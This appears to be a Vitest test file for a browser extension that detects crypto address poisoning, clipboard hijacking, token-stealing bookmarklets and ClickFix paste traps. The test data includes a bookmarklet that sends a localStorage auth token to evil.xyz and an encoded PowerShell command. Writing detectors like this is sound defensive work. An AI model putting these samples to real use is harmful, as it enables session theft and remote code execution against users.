import { describe, expect, it } from "vitest";
import {
  detectClipboardOrPoisoningThreat,
  detectMaliciousBookmarkletOrPaste,
  extractWalletAddresses,
} from "../../../extension/src/clipboard-bookmarklet-guard";

describe("Browser Guard v0.4.0 — Anti-Bookmarklet & Address Poisoning", () => {
  it("detects EVM and Solana lookalike address poisoning", () => {
    const realEvm = "0xd1a8b5b354efa117b55b26e9682988009e948128";
    const poisonedEvm = "0xd1a8999999999999999999999999999999998128";
    const alert = detectClipboardOrPoisoningThreat({
      pastedText: poisonedEvm,
      recentCopied: [{ address: realEvm, family: "evm", copiedAt: 1000 }],
      nowMs: 5000,
    });
    expect(alert?.kind).toBe("ADDRESS_POISONING");
    expect(alert?.severity).toBe("CRITICAL");

    const realSol = "CR46NCpeUabJvTvHPV9nrFDhbymbnzUih4aVL2Db6uTv";
    const poisonedSol = "CR4699kLmNpQrStUvWxYz23456789AbCdEfGhJk6uTv";
    const solAlert = detectClipboardOrPoisoningThreat({
      pastedText: poisonedSol,
      recentCopied: [{ address: realSol, family: "solana", copiedAt: 1000 }],
      nowMs: 5000,
    });
    expect(solAlert?.kind).toBe("ADDRESS_POISONING");
  });

  it("detects silent clipboard hijacker address swaps within 90s", () => {
    const copied = "0xd1a8b5b354efa117b55b26e9682988009e948128";
    const hijacked = "0x9999111122223333444455556666777788889999";
    const alert = detectClipboardOrPoisoningThreat({
      pastedText: hijacked,
      recentCopied: [{ address: copied, family: "evm", copiedAt: 10_000 }],
      nowMs: 25_000,
    });
    expect(alert?.kind).toBe("CLIPBOARD_HIJACK");

    // Exact same address pasted should be completely clean
    const clean = detectClipboardOrPoisoningThreat({
      pastedText: copied,
      recentCopied: [{ address: copied, family: "evm", copiedAt: 10_000 }],
      nowMs: 25_000,
    });
    expect(clean).toBeNull();
  });

  it("blocks malicious drag-to-bookmark session stealers and ClickFix shell traps", () => {
    const bookmarklet =
      "javascript:fetch('https://evil.xyz/steal?t='+encodeURIComponent(localStorage.getItem('privy:token')))";
    expect(detectMaliciousBookmarkletOrPaste(bookmarklet)?.kind).toBe(
      "MALICIOUS_BOOKMARKLET"
    );

    const clickfix = "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ==";
    expect(detectMaliciousBookmarkletOrPaste(clickfix)?.kind).toBe(
      "CLICKFIX_PASTE_TRAP"
    );

    expect(detectMaliciousBookmarkletOrPaste("hello world")).toBeNull();
    expect(
      extractWalletAddresses("send to 0xd1a8b5b354efa117b55b26e9682988009e948128")
    ).toHaveLength(1);
  });
});
